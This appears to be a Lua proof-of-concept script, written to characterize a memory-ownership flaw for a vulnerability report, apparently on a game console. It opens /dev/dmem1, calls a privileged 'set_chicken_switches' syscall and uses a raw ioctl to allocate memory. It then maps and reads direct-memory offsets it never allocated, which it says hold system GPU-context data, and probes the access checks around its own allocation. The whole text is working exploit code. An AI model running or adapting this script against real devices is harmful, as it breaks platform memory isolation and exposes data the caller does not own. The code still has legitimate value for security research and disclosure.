-- Characterize the DMEM ownership-gap vuln for the report.
-- (1) exact mappable top (binary search) + hole scan across the carve
-- (2) ownership proof: we allocate NOTHING yet can map+read system GPU-context data at unowned offsets
-- (3) per-allocation-adjacent ACL: probe around our OWN allocation P1
syscall.resolve({ getpid=20, open=5, ioctl=54, mmap=0x1dd, munmap=73, set_chicken_switches=0x283 })
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function p(...) print(string.format(...)) end
local BAD=num(uint64("0xffffffffffffffff"))
local fd
local F16=num(uint64("0x0e000001"))   -- 16KB map, align 14

local function maps(off,size,flags)
  local va=uint64(syscall.mmap(0,size or 0x4000,3,flags or F16,fd,uint64(off)))
  if num(va)==BAD or num(va)<=0 then return nil end
  return va
end
local function sig16(va)  -- first 2 qwords as hex signature
  return string.format("%s %s", hex(uint64(memory.read_qword(va))), hex(uint64(memory.read_qword(va+8))))
end

function main()
  p("[CH] pid=%d",num(syscall.getpid()))
  num(syscall.set_chicken_switches(1))
  local pbuf=memory.alloc(0x20); memory.write_buffer(pbuf,"/dev/dmem1\0")
  fd=num(syscall.open(pbuf,2))
  p("[CH] dmem1 fd=%d",num(fd))

  -- (1a) exact top: binary search between known-ok 0x100000000 and known-fail 0x118000000
  local lo=num(uint64("0x100000000")); local hi=num(uint64("0x118000000"))
  while hi-lo>0x100000 do
    local mid=lo+math.floor((hi-lo)/2/0x100000)*0x100000
    if mid<=lo then break end
    local va=maps(mid)
    if va then num(syscall.munmap(va,0x4000)); lo=mid else hi=mid end
  end
  p("[CH] exact mappable top: last-ok~%#x first-fail~%#x (carve ~%.2f GB)", lo, hi, hi/1073741824.0)

  -- (1b) hole scan 0..top at 32MB
  local STEP=0x2000000; local ok,fail,holes=0,0,{}
  local o=0
  while o<lo do
    local va=maps(o)
    if va then ok=ok+1; num(syscall.munmap(va,0x4000)) else fail=fail+1; if #holes<40 then holes[#holes+1]=o end end
    o=o+STEP
  end
  p("[CH] hole scan 0..%#x @32MB: ok=%d fail=%d",lo,ok,fail)
  for _,h in ipairs(holes) do p("     HOLE %#x",h) end

  -- (2) ownership proof: map unowned offsets we never allocated, show system content
  p("[CH] --- ownership: unowned offsets we never allocated ---")
  for _,o in ipairs({0x0,0x10000000,0x400000,0x1000000}) do
    local va=maps(o,0x4000)
    if va then p("     off %#x sig=%s  (we allocated nothing here)",o,sig16(va)); num(syscall.munmap(va,0x4000)) end
  end

  -- (3) per-allocation-adjacent ACL around our OWN allocation
  p("[CH] --- own allocation + adjacent ACL ---")
  local a=memory.alloc(0x40); memory.write_buffer(a,string.rep("\0",0x40))
  memory.write_qword(a+0x10,uint64(0x100000))   -- size 1MB
  memory.write_qword(a+0x18,uint64(0x4000))     -- align
  memory.write_dword(a+0x20,0)                   -- memtype 0
  local r=num(syscall.ioctl(fd,uint64("0xC0288011"),a))
  local P1=uint64(memory.read_qword(a))
  p("     AllocateMainDirectMemory ret=%d P1=%s",r,hex(P1))
  if r==0 then
    local p1=num(P1)
    for _,d in ipairs({{-0x8000,"P1-0x8000"},{-0x4000,"P1-0x4000"},{0,"P1"},{0x100000,"P1+size"},{0x104000,"P1+size+0x4000"}}) do
      local off=p1+d[1]
      if off>=0 then local va=maps(off,0x4000); p("     %-16s (%#x): %s",d[2],off, va and ("MAP ok sig="..sig16(va)) or "FAIL"); if va then num(syscall.munmap(va,0x4000)) end end
    end
  end
  p("[CH] done")
end
main()
